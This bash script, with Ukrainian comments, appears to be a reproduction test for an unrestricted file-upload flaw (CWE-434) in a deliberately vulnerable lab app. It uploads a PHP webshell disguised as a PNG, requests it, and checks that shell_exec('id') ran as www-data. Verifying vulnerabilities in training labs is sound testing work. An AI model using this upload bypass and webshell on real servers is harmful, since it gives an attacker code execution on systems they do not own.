#!/usr/bin/env bash
# V-04 CWE-434: завантаження файлу з виконанням коду на сервері (upload, low).
set -euo pipefail; cd "$(dirname "$0")"; source ./_lib.sh
JAR=$(mktemp); SHELL_F=$(mktemp --suffix=.php); trap 'rm -f "$JAR" "$SHELL_F"' EXIT
login "$JAR"; set_level "$JAR" low
# Нешкідливий PHP-«вебшел»: друкує унікальний маркер і вивід id.
printf '%s\n' '<?php echo "V04MARKER:"; echo shell_exec("id"); ?>' > "$SHELL_F"
echo "[V-04] Завантаження v04shell.php у hackable/uploads/ (security=low)"
curl -s -b "$JAR" -F "uploaded=@$SHELL_F;filename=v04shell.php;type=image/png" -F "Upload=Upload" \
  "$BASE/vulnerabilities/upload/" | sed -n '/<pre>/,/<\/pre>/p' | sed 's/<[^>]*>//g'
echo "[V-04] Виклик завантаженого файлу як PHP:"
RESP=$(curl -s -b "$JAR" "$BASE/hackable/uploads/v04shell.php")
echo "$RESP"
if echo "$RESP" | grep -q 'V04MARKER:uid=33(www-data)'; then echo "[V-04] ПІДТВЕРДЖЕНО: завантажений PHP виконано сервером"; else echo "[V-04] не відтворено (ймовірно, виправлено)"; exit 1; fi
